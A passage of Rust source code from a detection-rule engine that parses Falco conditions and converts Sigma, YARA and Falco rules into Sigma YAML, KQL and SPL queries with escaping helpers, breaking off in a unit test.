    if depth > MAX_CONDITION_DEPTH {
        return Err(DetectionError::InvalidCondition(
            "Falco condition exceeds maximum nesting depth".to_string(),
        ));
    }
    if matches!(tokens.get(*pos), Some(FalcoTok::LParen)) {
        *pos += 1;
        let inner = parse_falco_or(tokens, pos, depth + 1, lists)?;
        if !matches!(tokens.get(*pos), Some(FalcoTok::RParen)) {
            return Err(DetectionError::InvalidCondition(
                "missing closing `)` in Falco condition".to_string(),
            ));
        }
        *pos += 1;
        return Ok(inner);
    }

    let field = match tokens.get(*pos) {
        Some(FalcoTok::Word(w)) => {
            *pos += 1;
            w.clone()
        }
        _ => {
            return Err(DetectionError::InvalidCondition(
                "expected Falco field identifier".to_string(),
            ));
        }
    };

    let op_tok = tokens.get(*pos).ok_or_else(|| {
        DetectionError::InvalidCondition(format!("expected operator after field '{field}'"))
    })?;

    let op = match op_tok {
        FalcoTok::Eq => {
            *pos += 1;
            FalcoOp::Eq(consume_falco_value(tokens, pos)?)
        }
        FalcoTok::Neq => {
            *pos += 1;
            FalcoOp::Neq(consume_falco_value(tokens, pos)?)
        }
        FalcoTok::Word(w) if w.eq_ignore_ascii_case("contains") => {
            *pos += 1;
            FalcoOp::Contains(consume_falco_value(tokens, pos)?)
        }
        FalcoTok::Word(w) if w.eq_ignore_ascii_case("icontains") => {
            *pos += 1;
            FalcoOp::IContains(consume_falco_value(tokens, pos)?)
        }
        FalcoTok::Word(w) if w.eq_ignore_ascii_case("startswith") => {
            *pos += 1;
            FalcoOp::StartsWith(consume_falco_value(tokens, pos)?)
        }
        FalcoTok::Word(w) if w.eq_ignore_ascii_case("endswith") => {
            *pos += 1;
            FalcoOp::EndsWith(consume_falco_value(tokens, pos)?)
        }
        FalcoTok::Word(w) if w.eq_ignore_ascii_case("exists") => {
            *pos += 1;
            FalcoOp::Exists
        }
        FalcoTok::Word(w) if w.eq_ignore_ascii_case("in") => {
            *pos += 1;
            if !matches!(tokens.get(*pos), Some(FalcoTok::LParen)) {
                return Err(DetectionError::InvalidCondition(format!(
                    "expected `(` after `{field} in`"
                )));
            }
            *pos += 1;
            let mut items = Vec::new();
            while !matches!(tokens.get(*pos), Some(FalcoTok::RParen) | None) {
                let raw_val = consume_falco_value(tokens, pos)?;
                if let Some(list_vals) = lists.get(&raw_val) {
                    if items.len().saturating_add(list_vals.len()) > MAX_FALCO_IN_ITEMS {
                        return Err(DetectionError::InvalidCondition(format!(
                            "`{field} in (...)` exceeded maximum expanded item limit ({MAX_FALCO_IN_ITEMS})"
                        )));
                    }
                    items.extend(list_vals.iter().cloned());
                } else {
                    if items.len() >= MAX_FALCO_IN_ITEMS {
                        return Err(DetectionError::InvalidCondition(format!(
                            "`{field} in (...)` exceeded maximum expanded item limit ({MAX_FALCO_IN_ITEMS})"
                        )));
                    }
                    items.push(raw_val);
                }
                if matches!(tokens.get(*pos), Some(FalcoTok::Comma)) {
                    *pos += 1;
                }
            }
            if !matches!(tokens.get(*pos), Some(FalcoTok::RParen)) {
                return Err(DetectionError::InvalidCondition(format!(
                    "missing closing `)` in `{field} in (...)`"
                )));
            }
            *pos += 1;
            FalcoOp::In(items)
        }
        other => {
            return Err(DetectionError::InvalidCondition(format!(
                "unsupported Falco operator '{other:?}' after '{field}'"
            )));
        }
    };

    Ok(FalcoExpr::Pred { field, op })
}

fn consume_falco_value(tokens: &[FalcoTok], pos: &mut usize) -> Result<String, DetectionError> {
    match tokens.get(*pos) {
        Some(FalcoTok::Quoted(s) | FalcoTok::Word(s)) => {
            *pos += 1;
            Ok(s.clone())
        }
        _ => Err(DetectionError::InvalidCondition(
            "expected scalar value in Falco predicate".to_string(),
        )),
    }
}

fn eval_falco_expr(expr: &FalcoExpr, event: &JsonValue, indicators: &mut Vec<String>) -> bool {
    match expr {
        FalcoExpr::Pred { field, op } => {
            let field_val = lookup_json_field(event, field);
            let matched = match op {
                FalcoOp::Exists => field_val.is_some_and(|v| !v.is_null()),
                FalcoOp::Eq(expected) => field_val
                    .map(json_value_to_strings)
                    .is_some_and(|vals| vals.iter().any(|v| v == expected)),
                FalcoOp::Neq(expected) => field_val
                    .map(json_value_to_strings)
                    .is_some_and(|vals| vals.iter().all(|v| v != expected)),
                FalcoOp::Contains(needle) => field_val
                    .map(json_value_to_strings)
                    .is_some_and(|vals| vals.iter().any(|v| v.contains(needle.as_str()))),
                FalcoOp::IContains(needle) => {
                    let needle_lower = needle.to_ascii_lowercase();
                    field_val.map(json_value_to_strings).is_some_and(|vals| {
                        vals.iter()
                            .any(|v| v.to_ascii_lowercase().contains(&needle_lower))
                    })
                }
                FalcoOp::StartsWith(prefix) => field_val
                    .map(json_value_to_strings)
                    .is_some_and(|vals| vals.iter().any(|v| v.starts_with(prefix.as_str()))),
                FalcoOp::EndsWith(suffix) => field_val
                    .map(json_value_to_strings)
                    .is_some_and(|vals| vals.iter().any(|v| v.ends_with(suffix.as_str()))),
                FalcoOp::In(set) => field_val
                    .map(json_value_to_strings)
                    .is_some_and(|vals| vals.iter().any(|v| set.iter().any(|s| s == v))),
            };
            if matched {
                indicators.push(format_falco_indicator(field, op));
            }
            matched
        }
        FalcoExpr::Not(inner) => {
            let mut inner_ind = Vec::new();
            !eval_falco_expr(inner, event, &mut inner_ind)
        }
        FalcoExpr::And(lhs, rhs) => {
            let mut l_ind = Vec::new();
            let mut r_ind = Vec::new();
            let l_ok = eval_falco_expr(lhs, event, &mut l_ind);
            let r_ok = eval_falco_expr(rhs, event, &mut r_ind);
            if l_ok && r_ok {
                indicators.extend(l_ind);
                indicators.extend(r_ind);
                true
            } else {
                false
            }
        }
        FalcoExpr::Or(lhs, rhs) => {
            let mut l_ind = Vec::new();
            let mut r_ind = Vec::new();
            let l_ok = eval_falco_expr(lhs, event, &mut l_ind);
            let r_ok = eval_falco_expr(rhs, event, &mut r_ind);
            if l_ok {
                indicators.extend(l_ind);
            }
            if r_ok {
                indicators.extend(r_ind);
            }
            l_ok || r_ok
        }
    }
}

fn format_falco_indicator(field: &str, op: &FalcoOp) -> String {
    match op {
        FalcoOp::Eq(v) => format!("{field}={v}"),
        FalcoOp::Neq(v) => format!("{field}!={v}"),
        FalcoOp::Contains(v) => format!("{field} contains {v}"),
        FalcoOp::IContains(v) => format!("{field} icontains {v}"),
        FalcoOp::StartsWith(v) => format!("{field} startswith {v}"),
        FalcoOp::EndsWith(v) => format!("{field} endswith {v}"),
        FalcoOp::In(vs) => format!("{field} in ({})", vs.join(", ")),
        FalcoOp::Exists => format!("{field} exists"),
    }
}

// ============================================================================
// Shared JSON Field Lookup Helpers
// ============================================================================

fn lookup_json_field<'a>(root: &'a JsonValue, field: &str) -> Option<&'a JsonValue> {
    let obj = root.as_object()?;
    if let Some(direct) = obj.get(field) {
        return Some(direct);
    }
    let mut cur = root;
    for seg in field.split('.') {
        cur = cur.as_object()?.get(seg)?;
    }
    Some(cur)
}

fn json_value_to_strings(val: &JsonValue) -> Vec<String> {
    match val {
        JsonValue::String(s) => vec![s.clone()],
        JsonValue::Number(n) => vec![n.to_string()],
        JsonValue::Bool(b) => vec![b.to_string()],
        JsonValue::Array(arr) => arr
            .iter()
            .filter_map(|v| match v {
                JsonValue::String(s) => Some(s.clone()),
                JsonValue::Number(n) => Some(n.to_string()),
                JsonValue::Bool(b) => Some(b.to_string()),
                _ => None,
            })
            .collect(),
        JsonValue::Null | JsonValue::Object(_) => Vec::new(),
    }
}

// ============================================================================
// 4. Detection Rule Pack Export (Sigma YAML + Sentinel KQL + Splunk SPL)
// ============================================================================

#[derive(Debug, Serialize)]
struct ExportedSigmaLogSource {
    #[serde(skip_serializing_if = "Option::is_none")]
    category: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    product: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    service: Option<String>,
}

#[derive(Debug, Serialize)]
struct ExportedSigmaRule {
    title: String,
    id: String,
    status: String,
    description: String,
    logsource: ExportedSigmaLogSource,
    detection: BTreeMap<String, YamlValue>,
    level: String,
}

fn export_from_sigma(rule: &SigmaRule) -> Result<DetectionRulePack, DetectionError> {
    let rule_id = rule
        .id
        .as_deref()
        .map(sanitize_slug)
        .filter(|s| !s.is_empty())
        .unwrap_or_else(|| sanitize_slug(&rule.title));

    let mut detection_map = BTreeMap::new();
    for (name, sel) in &rule.selections {
        let safe_name = sanitize_yaml_key(name);
        detection_map.insert(safe_name, sigma_selection_to_yaml(sel));
    }
    detection_map.insert(
        "condition".to_string(),
        YamlValue::String(sanitize_control_chars(&rule.condition_raw)),
    );

    let exported = ExportedSigmaRule {
        title: sanitize_control_chars(&rule.title),
        id: rule_id.clone(),
        status: "experimental".to_string(),
        description: sanitize_control_chars(
            rule.description
                .as_deref()
                .unwrap_or("Exported Penta W17 Sigma detection rule"),
        ),
        logsource: ExportedSigmaLogSource {
            category: rule
                .logsource
                .category
                .as_deref()
                .map(sanitize_control_chars),
            product: rule
                .logsource
                .product
                .as_deref()
                .map(sanitize_control_chars),
            service: rule
                .logsource
                .service
                .as_deref()
                .map(sanitize_control_chars),
        },
        detection: detection_map,
        level: sanitize_level(rule.level.as_deref().unwrap_or("medium")),
    };

    let sigma_yaml = serde_yaml_ng::to_string(&exported)
        .map_err(|e| DetectionError::YamlSerialize(e.to_string()))?;

    let kql_table = kql_table_for_logsource(&rule.logsource);
    let kql_where = sigma_cond_to_kql(&rule.condition, &rule.selections);
    let kql_query = format!("{kql_table}\n| where {kql_where}");

    let spl_expr = sigma_cond_to_spl(&rule.condition, &rule.selections);
    let spl_query = format!("index=* {spl_expr}");

    Ok(DetectionRulePack {
        rule_id,
        rule_name: sanitize_control_chars(&rule.title),
        source_kind: DetectionRuleKind::Sigma,
        sigma_yaml,
        kql_query,
        spl_query,
    })
}

fn export_from_yara(rule: &YaraRule) -> Result<DetectionRulePack, DetectionError> {
    let rule_id = sanitize_slug(&rule.name);
    let mut indicators = Vec::new();
    for (ident, pat) in &rule.strings {
        match pat {
            YaraPattern::Text { bytes, .. } => {
                indicators.push(sanitize_control_chars(&String::from_utf8_lossy(bytes)));
            }
            YaraPattern::Hex(hex_bytes) => {
                let hex_str: String = hex_bytes
                    .iter()
                    .map(|b| b.map_or_else(|| "??".to_string(), |v| format!("{v:02x}")))
                    .collect();
                indicators.push(format!("{ident}:{hex_str}"));
            }
        }
    }

    let mut sel_map = serde_yaml_ng::Mapping::new();
    sel_map.insert(
        YamlValue::String("Payload|contains".to_string()),
        YamlValue::Sequence(
            indicators
                .iter()
                .map(|s| YamlValue::String(s.clone()))
                .collect(),
        ),
    );
    let mut detection = BTreeMap::new();
    detection.insert("selection".to_string(), YamlValue::Mapping(sel_map));
    detection.insert(
        "condition".to_string(),
        YamlValue::String("selection".to_string()),
    );

    let exported = ExportedSigmaRule {
        title: sanitize_control_chars(&rule.name),
        id: rule_id.clone(),
        status: "experimental".to_string(),
        description: sanitize_control_chars(
            rule.description
                .as_deref()
                .unwrap_or("Exported Penta W17 YARA indicator rule"),
        ),
        logsource: ExportedSigmaLogSource {
            category: Some("file_event".to_string()),
            product: Some("generic".to_string()),
            service: None,
        },
        detection,
        level: "high".to_string(),
    };
    let sigma_yaml = serde_yaml_ng::to_string(&exported)
        .map_err(|e| DetectionError::YamlSerialize(e.to_string()))?;

    let kql_joiner = match rule.condition {
        YaraCondExpr::AllOfThem => " and ",
        _ => " or ",
    };
    let kql_terms: Vec<String> = indicators
        .iter()
        .map(|s| format!("Payload contains {}", escape_kql_string(s)))
        .collect();
    let kql_where = if kql_terms.is_empty() {
        "false".to_string()
    } else {
        kql_terms.join(kql_joiner)
    };
    let kql_query = format!("DeviceFileEvents\n| where {kql_where}");

    let spl_joiner = match rule.condition {
        YaraCondExpr::AllOfThem => " AND ",
        _ => " OR ",
    };
    let spl_terms: Vec<String> = indicators
        .iter()
        .map(|s| format!("Payload={}", escape_spl_contains(s)))
        .collect();
    let spl_where = if spl_terms.is_empty() {
        "\"\"".to_string()
    } else {
        format!("({})", spl_terms.join(spl_joiner))
    };
    let spl_query = format!("index=* {spl_where}");

    Ok(DetectionRulePack {
        rule_id,
        rule_name: sanitize_control_chars(&rule.name),
        source_kind: DetectionRuleKind::Yara,
        sigma_yaml,
        kql_query,
        spl_query,
    })
}

fn export_from_falco(rule: &FalcoRule) -> Result<DetectionRulePack, DetectionError> {
    let rule_id = sanitize_slug(&rule.name);
    let mut sel_map = serde_yaml_ng::Mapping::new();
    collect_falco_sigma_clauses(&rule.condition, &mut sel_map);

    let mut detection = BTreeMap::new();
    detection.insert("selection".to_string(), YamlValue::Mapping(sel_map));
    detection.insert(
        "condition".to_string(),
        YamlValue::String("selection".to_string()),
    );

    let level = match rule
        .priority
        .as_deref()
        .unwrap_or("warning")
        .to_ascii_lowercase()
        .as_str()
    {
        "emergency" | "alert" | "critical" => "critical",
        "error" => "high",
        "warning" => "medium",
        _ => "low",
    };

    let exported = ExportedSigmaRule {
        title: sanitize_control_chars(&rule.name),
        id: rule_id.clone(),
        status: "experimental".to_string(),
        description: sanitize_control_chars(
            rule.desc
                .as_deref()
                .unwrap_or("Exported Penta W17 Falco runtime detection rule"),
        ),
        logsource: ExportedSigmaLogSource {
            category: Some("process_creation".to_string()),
            product: Some("linux".to_string()),
            service: Some("falco".to_string()),
        },
        detection,
        level: level.to_string(),
    };
    let sigma_yaml = serde_yaml_ng::to_string(&exported)
        .map_err(|e| DetectionError::YamlSerialize(e.to_string()))?;

    let kql_where = falco_expr_to_kql(&rule.condition);
    let kql_query = format!("ContainerLogV2\n| where {kql_where}");

    let spl_expr = falco_expr_to_spl(&rule.condition);
    let spl_query = format!("index=* sourcetype=falco {spl_expr}");

    Ok(DetectionRulePack {
        rule_id,
        rule_name: sanitize_control_chars(&rule.name),
        source_kind: DetectionRuleKind::Falco,
        sigma_yaml,
        kql_query,
        spl_query,
    })
}

fn collect_falco_sigma_clauses(expr: &FalcoExpr, out: &mut serde_yaml_ng::Mapping) {
    match expr {
        FalcoExpr::Pred { field, op } => {
            let safe_field = sanitize_yaml_key(field);
            match op {
                FalcoOp::Eq(v) => {
                    out.insert(
                        YamlValue::String(safe_field),
                        YamlValue::String(sanitize_control_chars(v)),
                    );
                }
                FalcoOp::Contains(v) | FalcoOp::IContains(v) => {
                    out.insert(
                        YamlValue::String(format!("{safe_field}|contains")),
                        YamlValue::String(sanitize_control_chars(v)),
                    );
                }
                FalcoOp::StartsWith(v) => {
                    out.insert(
                        YamlValue::String(format!("{safe_field}|startswith")),
                        YamlValue::String(sanitize_control_chars(v)),
                    );
                }
                FalcoOp::EndsWith(v) => {
                    out.insert(
                        YamlValue::String(format!("{safe_field}|endswith")),
                        YamlValue::String(sanitize_control_chars(v)),
                    );
                }
                FalcoOp::In(vs) => {
                    out.insert(
                        YamlValue::String(safe_field),
                        YamlValue::Sequence(
                            vs.iter()
                                .map(|s| YamlValue::String(sanitize_control_chars(s)))
                                .collect(),
                        ),
                    );
                }
                FalcoOp::Neq(_) | FalcoOp::Exists => {}
            }
        }
        FalcoExpr::And(l, r) | FalcoExpr::Or(l, r) => {
            collect_falco_sigma_clauses(l, out);
            collect_falco_sigma_clauses(r, out);
        }
        FalcoExpr::Not(_) => {}
    }
}

fn sigma_selection_to_yaml(sel: &SigmaSelection) -> YamlValue {
    match sel {
        SigmaSelection::Map(clauses) => YamlValue::Mapping(clauses_to_yaml_map(clauses)),
        SigmaSelection::MapList(list) => YamlValue::Sequence(
            list.iter()
                .map(|c| YamlValue::Mapping(clauses_to_yaml_map(c)))
                .collect(),
        ),
        SigmaSelection::Keywords(kws) => YamlValue::Sequence(
            kws.iter()
                .map(|k| YamlValue::String(sanitize_control_chars(k)))
                .collect(),
        ),
    }
}

fn clauses_to_yaml_map(clauses: &[SigmaFieldClause]) -> serde_yaml_ng::Mapping {
    let mut map = serde_yaml_ng::Mapping::new();
    for c in clauses {
        let mut key = sanitize_yaml_key(&c.field);
        match c.mode {
            SigmaMatchMode::Exact => {}
            SigmaMatchMode::Contains => key.push_str("|contains"),
            SigmaMatchMode::StartsWith => key.push_str("|startswith"),
            SigmaMatchMode::EndsWith => key.push_str("|endswith"),
        }
        if c.require_all {
            key.push_str("|all");
        }
        if c.cased {
            key.push_str("|cased");
        }
        let val = if c.values.len() == 1 {
            YamlValue::String(sanitize_control_chars(&c.values[0]))
        } else {
            YamlValue::Sequence(
                c.values
                    .iter()
                    .map(|v| YamlValue::String(sanitize_control_chars(v)))
                    .collect(),
            )
        };
        map.insert(YamlValue::String(key), val);
    }
    map
}

fn kql_table_for_logsource(ls: &SigmaLogSource) -> &'static str {
    match ls.category.as_deref().unwrap_or("") {
        "process_creation" => "DeviceProcessEvents",
        "network_connection" => "DeviceNetworkEvents",
        "file_event" => "DeviceFileEvents",
        "dns_query" => "DnsEvents",
        _ => "SecurityEvent",
    }
}

fn sigma_cond_to_kql(
    expr: &SigmaCondExpr,
    selections: &BTreeMap<String, SigmaSelection>,
) -> String {
    match expr {
        SigmaCondExpr::Ident(name) => selections
            .get(name)
            .map_or_else(|| "false".to_string(), sigma_selection_to_kql),
        SigmaCondExpr::OneOfThem => {
            let parts: Vec<String> = selections.values().map(sigma_selection_to_kql).collect();
            join_or_kql(&parts)
        }
        SigmaCondExpr::AllOfThem => {
            let parts: Vec<String> = selections.values().map(sigma_selection_to_kql).collect();
            join_and_kql(&parts)
        }
        SigmaCondExpr::OneOfPrefix(p) => {
            let parts: Vec<String> = selections
                .iter()
                .filter(|(k, _)| k.starts_with(p.as_str()))
                .map(|(_, s)| sigma_selection_to_kql(s))
                .collect();
            join_or_kql(&parts)
        }
        SigmaCondExpr::AllOfPrefix(p) => {
            let parts: Vec<String> = selections
                .iter()
                .filter(|(k, _)| k.starts_with(p.as_str()))
                .map(|(_, s)| sigma_selection_to_kql(s))
                .collect();
            join_and_kql(&parts)
        }
        SigmaCondExpr::Not(inner) => format!("not({})", sigma_cond_to_kql(inner, selections)),
        SigmaCondExpr::And(l, r) => format!(
            "({}) and ({})",
            sigma_cond_to_kql(l, selections),
            sigma_cond_to_kql(r, selections)
        ),
        SigmaCondExpr::Or(l, r) => format!(
            "({}) or ({})",
            sigma_cond_to_kql(l, selections),
            sigma_cond_to_kql(r, selections)
        ),
    }
}

fn sigma_selection_to_kql(sel: &SigmaSelection) -> String {
    match sel {
        SigmaSelection::Map(clauses) => {
            let parts: Vec<String> = clauses.iter().map(sigma_clause_to_kql).collect();
            join_and_kql(&parts)
        }
        SigmaSelection::MapList(list) => {
            let parts: Vec<String> = list
                .iter()
                .map(|clauses| {
                    let inner: Vec<String> = clauses.iter().map(sigma_clause_to_kql).collect();
                    join_and_kql(&inner)
                })
                .collect();
            join_or_kql(&parts)
        }
        SigmaSelection::Keywords(kws) => {
            let parts: Vec<String> = kws
                .iter()
                .map(|k| format!("* contains {}", escape_kql_string(k)))
                .collect();
            join_or_kql(&parts)
        }
    }
}

fn sigma_clause_to_kql(clause: &SigmaFieldClause) -> String {
    let field = escape_kql_field(&clause.field);
    let op = match (clause.mode, clause.cased) {
        (SigmaMatchMode::Exact, true) => "==",
        (SigmaMatchMode::Exact, false) => "=~",
        (SigmaMatchMode::Contains, true) => "contains_cs",
        (SigmaMatchMode::Contains, false) => "contains",
        (SigmaMatchMode::StartsWith, true) => "startswith_cs",
        (SigmaMatchMode::StartsWith, false) => "startswith",
        (SigmaMatchMode::EndsWith, true) => "endswith_cs",
        (SigmaMatchMode::EndsWith, false) => "endswith",
    };
    let terms: Vec<String> = clause
        .values
        .iter()
        .map(|v| format!("{field} {op} {}", escape_kql_string(v)))
        .collect();
    if clause.require_all {
        join_and_kql(&terms)
    } else {
        join_or_kql(&terms)
    }
}

fn falco_expr_to_kql(expr: &FalcoExpr) -> String {
    match expr {
        FalcoExpr::Pred { field, op } => {
            let f = escape_kql_field(field);
            match op {
                FalcoOp::Eq(v) => format!("{f} == {}", escape_kql_string(v)),
                FalcoOp::Neq(v) => format!("{f} != {}", escape_kql_string(v)),
                FalcoOp::Contains(v) => format!("{f} contains_cs {}", escape_kql_string(v)),
                FalcoOp::IContains(v) => format!("{f} contains {}", escape_kql_string(v)),
                FalcoOp::StartsWith(v) => format!("{f} startswith_cs {}", escape_kql_string(v)),
                FalcoOp::EndsWith(v) => format!("{f} endswith_cs {}", escape_kql_string(v)),
                FalcoOp::In(vs) => {
                    let list: Vec<String> = vs.iter().map(|s| escape_kql_string(s)).collect();
                    format!("{f} in ({})", list.join(", "))
                }
                FalcoOp::Exists => format!("isnotempty({f})"),
            }
        }
        FalcoExpr::Not(inner) => format!("not({})", falco_expr_to_kql(inner)),
        FalcoExpr::And(l, r) => {
            format!("({}) and ({})", falco_expr_to_kql(l), falco_expr_to_kql(r))
        }
        FalcoExpr::Or(l, r) => format!("({}) or ({})", falco_expr_to_kql(l), falco_expr_to_kql(r)),
    }
}

fn sigma_cond_to_spl(
    expr: &SigmaCondExpr,
    selections: &BTreeMap<String, SigmaSelection>,
) -> String {
    match expr {
        SigmaCondExpr::Ident(name) => selections
            .get(name)
            .map_or_else(|| "false".to_string(), sigma_selection_to_spl),
        SigmaCondExpr::OneOfThem => {
            let parts: Vec<String> = selections.values().map(sigma_selection_to_spl).collect();
            join_or_spl(&parts)
        }
        SigmaCondExpr::AllOfThem => {
            let parts: Vec<String> = selections.values().map(sigma_selection_to_spl).collect();
            join_and_spl(&parts)
        }
        SigmaCondExpr::OneOfPrefix(p) => {
            let parts: Vec<String> = selections
                .iter()
                .filter(|(k, _)| k.starts_with(p.as_str()))
                .map(|(_, s)| sigma_selection_to_spl(s))
                .collect();
            join_or_spl(&parts)
        }
        SigmaCondExpr::AllOfPrefix(p) => {
            let parts: Vec<String> = selections
                .iter()
                .filter(|(k, _)| k.starts_with(p.as_str()))
                .map(|(_, s)| sigma_selection_to_spl(s))
                .collect();
            join_and_spl(&parts)
        }
        SigmaCondExpr::Not(inner) => format!("NOT ({})", sigma_cond_to_spl(inner, selections)),
        SigmaCondExpr::And(l, r) => format!(
            "({} AND {})",
            sigma_cond_to_spl(l, selections),
            sigma_cond_to_spl(r, selections)
        ),
        SigmaCondExpr::Or(l, r) => format!(
            "({} OR {})",
            sigma_cond_to_spl(l, selections),
            sigma_cond_to_spl(r, selections)
        ),
    }
}

fn sigma_selection_to_spl(sel: &SigmaSelection) -> String {
    match sel {
        SigmaSelection::Map(clauses) => {
            let parts: Vec<String> = clauses.iter().map(sigma_clause_to_spl).collect();
            join_and_spl(&parts)
        }
        SigmaSelection::MapList(list) => {
            let parts: Vec<String> = list
                .iter()
                .map(|clauses| {
                    let inner: Vec<String> = clauses.iter().map(sigma_clause_to_spl).collect();
                    join_and_spl(&inner)
                })
                .collect();
            join_or_spl(&parts)
        }
        SigmaSelection::Keywords(kws) => {
            let parts: Vec<String> = kws.iter().map(|k| escape_spl_contains(k)).collect();
            join_or_spl(&parts)
        }
    }
}

fn sigma_clause_to_spl(clause: &SigmaFieldClause) -> String {
    let field = escape_spl_field(&clause.field);
    let terms: Vec<String> = clause
        .values
        .iter()
        .map(|v| {
            let lit = match clause.mode {
                SigmaMatchMode::Exact => escape_spl_exact(v),
                SigmaMatchMode::Contains => escape_spl_contains(v),
                SigmaMatchMode::StartsWith => escape_spl_startswith(v),
                SigmaMatchMode::EndsWith => escape_spl_endswith(v),
            };
            format!("{field}={lit}")
        })
        .collect();
    if clause.require_all {
        join_and_spl(&terms)
    } else {
        join_or_spl(&terms)
    }
}

fn falco_expr_to_spl(expr: &FalcoExpr) -> String {
    match expr {
        FalcoExpr::Pred { field, op } => {
            let f = escape_spl_field(field);
            match op {
                FalcoOp::Eq(v) => format!("{f}={}", escape_spl_exact(v)),
                FalcoOp::Neq(v) => format!("{f}!={}", escape_spl_exact(v)),
                FalcoOp::Contains(v) | FalcoOp::IContains(v) => {
                    format!("{f}={}", escape_spl_contains(v))
                }
                FalcoOp::StartsWith(v) => format!("{f}={}", escape_spl_startswith(v)),
                FalcoOp::EndsWith(v) => format!("{f}={}", escape_spl_endswith(v)),
                FalcoOp::In(vs) => {
                    let terms: Vec<String> = vs
                        .iter()
                        .map(|s| format!("{f}={}", escape_spl_exact(s)))
                        .collect();
                    join_or_spl(&terms)
                }
                FalcoOp::Exists => format!("{f}=\"*\""),
            }
        }
        FalcoExpr::Not(inner) => format!("NOT ({})", falco_expr_to_spl(inner)),
        FalcoExpr::And(l, r) => format!("({} AND {})", falco_expr_to_spl(l), falco_expr_to_spl(r)),
        FalcoExpr::Or(l, r) => format!("({} OR {})", falco_expr_to_spl(l), falco_expr_to_spl(r)),
    }
}

fn join_and_kql(parts: &[String]) -> String {
    match parts.len() {
        0 => "false".to_string(),
        1 => parts[0].clone(),
        _ => format!("({})", parts.join(" and ")),
    }
}

fn join_or_kql(parts: &[String]) -> String {
    match parts.len() {
        0 => "false".to_string(),
        1 => parts[0].clone(),
        _ => format!("({})", parts.join(" or ")),
    }
}

fn join_and_spl(parts: &[String]) -> String {
    match parts.len() {
        0 => "\"\"".to_string(),
        1 => parts[0].clone(),
        _ => format!("({})", parts.join(" AND ")),
    }
}

fn join_or_spl(parts: &[String]) -> String {
    match parts.len() {
        0 => "\"\"".to_string(),
        1 => parts[0].clone(),
        _ => format!("({})", parts.join(" OR ")),
    }
}

// ============================================================================
// Strict Query & YAML Injection-Proof Escaping Helpers
// ============================================================================

/// Escape an untrusted string into a KQL double-quoted string literal (`"..."`).
fn escape_kql_string(input: &str) -> String {
    let mut out = String::with_capacity(input.len() + 2);
    out.push('"');
    for ch in input.chars() {
        match ch {
            '\\' => out.push_str("\\\\"),
            '"' => out.push_str("\\\""),
            '\n' => out.push_str("\\n"),
            '\r' => out.push_str("\\r"),
            '\t' => out.push_str("\\t"),
            c if c.is_control() => {}
            c => out.push(c),
        }
    }
    out.push('"');
    out
}

/// Sanitize a KQL column identifier, using `['escaped']` notation when non-alphanumeric chars appear.
fn escape_kql_field(field: &str) -> String {
    let clean: String = field.chars().filter(|c| !c.is_control()).collect();
    if !clean.is_empty()
        && clean
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || b == b'_')
        && !clean.as_bytes()[0].is_ascii_digit()
    {
        return clean;
    }
    let mut out = String::from("['");
    for ch in clean.chars() {
        match ch {
            '\\' => out.push_str("\\\\"),
            '\'' => out.push_str("\\'"),
            c => out.push(c),
        }
    }
    out.push_str("']");
    out
}

fn escape_spl_inner(input: &str) -> String {
    let mut out = String::with_capacity(input.len());
    for ch in input.chars() {
        match ch {
            '\\' => out.push_str("\\\\"),
            '"' => out.push_str("\\\""),
            '\n' => out.push_str("\\n"),
            '\r' => out.push_str("\\r"),
            '\t' => out.push_str("\\t"),
            c if c.is_control() => {}
            c => out.push(c),
        }
    }
    out
}

fn escape_spl_exact(input: &str) -> String {
    format!("\"{}\"", escape_spl_inner(input))
}

fn escape_spl_contains(input: &str) -> String {
    format!("\"*{}*\"", escape_spl_inner(input))
}

fn escape_spl_startswith(input: &str) -> String {
    format!("\"{}*\"", escape_spl_inner(input))
}

fn escape_spl_endswith(input: &str) -> String {
    format!("\"*{}\"", escape_spl_inner(input))
}

/// Sanitize a Splunk SPL field name to `[A-Za-z0-9_.-]` so field names can never inject pipes or
/// subsearch expressions.
fn escape_spl_field(field: &str) -> String {
    let clean: String = field
        .chars()
        .filter(|c| c.is_ascii_alphanumeric() || matches!(c, '_' | '.' | '-'))
        .collect();
    if clean.is_empty() {
        "field".to_string()
    } else {
        clean
    }
}

fn sanitize_control_chars(input: &str) -> String {
    input
        .chars()
        .map(|c| if c.is_control() { ' ' } else { c })
        .collect::<String>()
        .trim()
        .to_string()
}

fn sanitize_yaml_key(input: &str) -> String {
    let clean: String = input
        .chars()
        .filter(|c| c.is_ascii_alphanumeric() || matches!(c, '_' | '.' | '-'))
        .collect();
    if clean.is_empty() {
        "field".to_string()
    } else {
        clean
    }
}

fn sanitize_level(level: &str) -> String {
    match level.trim().to_ascii_lowercase().as_str() {
        "informational" | "info" => "informational".to_string(),
        "low" => "low".to_string(),
        "high" => "high".to_string(),
        "critical" => "critical".to_string(),
        _ => "medium".to_string(),
    }
}

fn sanitize_slug(input: &str) -> String {
    let mut out = String::with_capacity(input.len().min(64));
    let mut prev_dash = false;
    for ch in input.chars().take(64) {
        if ch.is_ascii_alphanumeric() {
            out.push(ch.to_ascii_lowercase());
            prev_dash = false;
        } else if !prev_dash && !out.is_empty() {
            out.push('-');
            prev_dash = true;
        }
    }
    let trimmed = out.trim_end_matches('-');
    if trimmed.is_empty() {
        "penta-detection-rule".to_string()
    } else {
        trimmed.to_string()
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    const YARA: &str = r#"rule Evil { strings: $a = "evil" condition: $a }"#;

    fn suite(
        kind: DetectionRuleKind,
        source: &str,
        cases: &[(bool, &str)],
    ) -> Result<DetectionTestReport, DetectionError> {
        let cases: Vec<_> = cases
            .iter()
            .enumerate()
            .map(|(i, (expected_match, payload))| DetectionTestCase {
                id: format!("c{i}"),
                description: String::new(),
                expected_match: *expected_match,
                payload: (*payload).to_string(),
                payload_hex: None,
            })
            .collect();
        let rule = DetectionRuleInput {
            kind,
            source: source.to_string(),
        };
        run_detection_test_suite(&rule, &cases)
    }

    #[test]
    fn a_rule_passes_only_when_tested_both_ways() -> Result<(), DetectionError> {
        use MissingCases::{Benign, Both, Match};
        use RuleOutcome::{Failed, NotProven, Passed};
        type Row<'a> = (&'a [(bool, &'a str)], RuleOutcome, Option<f64>, Option<f64>);
        let rows: [Row; 8] = [
            (&[], NotProven(Both), None, None),
            (&[(false, "good")], NotProven(Match), None, None),
            (&[(true, "evil")], NotProven(Benign), Some(1.0), Some(1.0)),
            (
                &[(true, "evil"), (false, "good")],
                Passed,
                Some(1.0),
                Some(1.0),
            ),
